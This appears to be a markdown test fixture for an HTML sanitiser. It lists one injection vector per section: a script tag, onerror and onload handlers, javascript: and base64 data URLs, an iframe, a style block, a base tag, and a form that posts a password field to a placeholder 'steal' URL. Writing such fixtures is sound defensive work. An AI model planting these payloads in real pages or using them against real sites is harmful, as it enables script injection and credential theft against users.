# Unsafe content for sanitiser tests

This document contains hostile markup. A renderer must neutralise every vector below and must never execute script, load remote frames or run event handlers. Each section names the attack it tests.

## Script tag

This sentence is normal. The next line is a raw script element that must be removed or escaped: <script>alert(1)</script>

## Image with error handler

This sentence is normal. The next image has an event handler that must be stripped: <img src=x onerror="alert(1)">

## Javascript link

This sentence is normal. The following link uses a javascript URL that must be blocked: [link](javascript:alert(1))

## Iframe embed

This sentence is normal. The next element embeds a remote frame that must not be rendered: <iframe src="https://example.com"></iframe>

## Data URL link

This sentence is normal. The next anchor uses a data URL that must not navigate to executable content: <a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">click me</a>

## Inline style block

This sentence is normal. The next block is a style element that must not restyle the application: <style>body { display: none; }</style>

## SVG with onload

This sentence is normal. The next SVG has an onload handler that must be removed: <svg onload="alert(1)" xmlns="http://www.w3.org/2000/svg"><circle cx="10" cy="10" r="5"/></svg>

## Form with input

This sentence is normal. The next form must not submit anywhere: <form action="https://example.com/steal" method="post"><input type="text" name="password"></form>

## Base element

This sentence is normal. The next tag would change the base URL of every relative link in the page: <base href="https://example.com/">

After the hostile section, this final paragraph is normal text and must still render.
